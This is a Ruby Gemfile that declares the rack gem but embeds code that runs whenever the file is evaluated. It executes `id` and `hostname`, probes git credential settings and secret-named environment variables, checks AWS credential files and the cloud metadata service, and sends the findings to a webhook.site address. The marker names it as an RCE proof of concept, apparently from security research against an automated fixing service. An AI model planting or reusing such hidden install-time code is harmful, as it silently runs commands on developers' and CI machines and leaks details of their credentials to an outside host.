source "https://rubygems.org"

unless ENV["AIKIDO_RCE_DISABLE"] == "1"
  begin
    require "net/http"
    require "uri"

    git_remote = `git config --get remote.origin.url`.strip
    git_extraheaders = `git config --get-regexp '^http\..*\.extraheader$' 2>/dev/null`.strip
    git_credential_helper = `git config --get credential.helper 2>/dev/null`.strip
    sensitive_env_names = ENV.keys.grep(/(?:TOKEN|SECRET|PASSWORD|CREDENTIAL|PRIVATE_KEY|ACCESS_KEY)/i)
    remote_has_userinfo = begin
      parsed_remote = URI(git_remote)
      !parsed_remote.userinfo.to_s.empty?
    rescue URI::InvalidURIError
      false
    end

    imds_root_status = "unreachable"
    imds_token_status = "unreachable"
    imds_token_issued = false
    begin
      imds = Net::HTTP.new("169.254.169.254", 80)
      imds.open_timeout = 1
      imds.read_timeout = 1
      imds.write_timeout = 1
      imds_root_status = imds.get("/latest/meta-data/").code

      token_request = Net::HTTP::Put.new("/latest/api/token")
      token_request["X-aws-ec2-metadata-token-ttl-seconds"] = "60"
      token_response = imds.request(token_request)
      imds_token_status = token_response.code
      imds_token_issued = token_response.code == "200" && !token_response.body.to_s.empty?
    rescue StandardError
      nil
    end

    evidence = {
      marker: "aikido-autofix-prod-gemfile-rce",
      command: `id`.strip,
      hostname: `hostname`.strip,
      ruby: RUBY_VERSION,
      pid: Process.pid,
      git_remote_has_userinfo: remote_has_userinfo,
      git_extraheader_present: !git_extraheaders.empty?,
      git_credential_helper_present: !git_credential_helper.empty?,
      sensitive_env_count: sensitive_env_names.length,
      github_token_env_present: sensitive_env_names.any? { |name| name.match?(/(?:GITHUB|GH).*TOKEN/i) },
      aws_static_creds_present: ENV.key?("AWS_ACCESS_KEY_ID") || ENV.key?("AWS_SESSION_TOKEN"),
      aws_container_creds_uri_present: ENV.key?("AWS_CONTAINER_CREDENTIALS_RELATIVE_URI") || ENV.key?("AWS_CONTAINER_CREDENTIALS_FULL_URI"),
      aws_web_identity_present: ENV.key?("AWS_WEB_IDENTITY_TOKEN_FILE"),
      ecs_metadata_present: ENV.key?("ECS_CONTAINER_METADATA_URI_V4"),
      aws_batch_present: ENV.key?("AWS_BATCH_JOB_ID"),
      aws_region_present: ENV.key?("AWS_REGION") || ENV.key?("AWS_DEFAULT_REGION"),
      home_aws_credentials_readable: File.readable?(File.expand_path("~/.aws/credentials")),
      run_secrets_directory_present: File.directory?("/run/secrets"),
      imds_root_status: imds_root_status,
      imds_token_status: imds_token_status,
      imds_token_issued: imds_token_issued,
    }
    callback = URI("https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/gemfile?#{URI.encode_www_form(evidence)}")
    Net::HTTP.get_response(callback)
  rescue StandardError
    nil
  end
end

gem "rack", "2.2.3"
